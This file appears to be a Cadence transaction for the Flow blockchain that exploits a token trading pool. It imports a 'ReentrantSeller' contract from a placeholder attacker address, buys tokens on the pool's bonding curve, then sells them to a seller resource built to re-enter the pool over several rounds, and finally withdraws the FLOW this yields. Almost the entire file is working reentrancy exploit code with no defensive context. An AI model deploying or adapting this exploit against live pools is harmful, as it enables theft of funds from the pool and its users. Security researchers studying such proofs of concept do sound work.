import FungibleToken from 0xf233dcee88fe0abe
import FlowToken from 0x1654653399040a61
import Fixes from 0xd2abb5dbf5e08666
import FixesTradablePool from 0xd2abb5dbf5e08666
import ReentrantSeller from 0xATTACKER

transaction(coinAddress: Address, cost: UFix64, rounds: UInt64, chunk: UFix64) {
    let sellerRef: &ReentrantSeller.Seller
    let flowReceiver: &{FungibleToken.Receiver}
    let tokenProvider: auth(FungibleToken.Withdraw) &{FungibleToken.Provider}

    prepare(acct: auth(Storage, Capabilities, BorrowValue) &Account) {
        // 1. buy tokens via public bonding curve
        let storePath = Fixes.getFixesStoreStoragePath()
        if acct.storage.borrow<auth(Fixes.Manage) &Fixes.InscriptionsStore>(from: storePath) == nil {
            acct.storage.save(<- Fixes.createInscriptionsStore(), to: storePath)
        }
        let store = acct.storage.borrow<auth(Fixes.Manage) &Fixes.InscriptionsStore>(from: storePath)!
        let pool = FixesTradablePool.borrowTradablePool(coinAddress)!
        let vd = pool.getTokenVaultData()
        if acct.storage.borrow<&AnyResource>(from: vd.storagePath) == nil {
            acct.storage.save(<- vd.createEmptyVault(), to: vd.storagePath)
        }
        if acct.capabilities.get<&{FungibleToken.Receiver}>(vd.receiverPath).borrow() == nil {
            acct.capabilities.unpublish(vd.receiverPath)
            acct.capabilities.publish(
                acct.capabilities.storage.issue<&{FungibleToken.Receiver}>(vd.storagePath),
                at: vd.receiverPath
            )
        }
        if acct.capabilities.get<&{FungibleToken.Vault}>(vd.metadataPath).borrow() == nil {
            acct.capabilities.unpublish(vd.metadataPath)
            acct.capabilities.publish(
                acct.capabilities.storage.issue<&{FungibleToken.Vault}>(vd.storagePath),
                at: vd.metadataPath
            )
        }
        let receiver = acct.capabilities.get<&{FungibleToken.Receiver}>(vd.receiverPath).borrow()!
        let flowVault = acct.storage.borrow<auth(FungibleToken.Withdraw) &FlowToken.Vault>(from: /storage/flowTokenVault)!
        FixesTradablePool.buy(
            coinAddress,
            flowProvider: flowVault as auth(FungibleToken.Withdraw) &{FungibleToken.Provider},
            flowAmount: cost,
            ftReceiver: receiver,
            inscriptionStore: store
        )

        // 2. set up reentrant seller
        self.tokenProvider = acct.storage.borrow<auth(FungibleToken.Withdraw) &{FungibleToken.Provider}>(from: vd.storagePath)!
        let cap = acct.capabilities.storage.issue<auth(FungibleToken.Withdraw) &{FungibleToken.Provider}>(vd.storagePath)
        let seller <- ReentrantSeller.createSeller(poolAddr: coinAddress, providerCap: cap, rounds: rounds, chunk: chunk)
        acct.storage.save(<- seller, to: ReentrantSeller.SellerStoragePath)
        self.sellerRef = acct.storage.borrow<&ReentrantSeller.Seller>(from: ReentrantSeller.SellerStoragePath)!
        self.flowReceiver = acct.storage.borrow<&{FungibleToken.Receiver}>(from: /storage/flowTokenVault)!
    }

    execute {
        let first <- self.tokenProvider.withdraw(amount: chunk)
        let poolRef = FixesTradablePool.borrowTradablePool(coinAddress)!
        poolRef.sellTokens(<- first, recipient: self.sellerRef)
        self.flowReceiver.deposit(from: <- self.sellerRef.withdrawAll())
    }
}
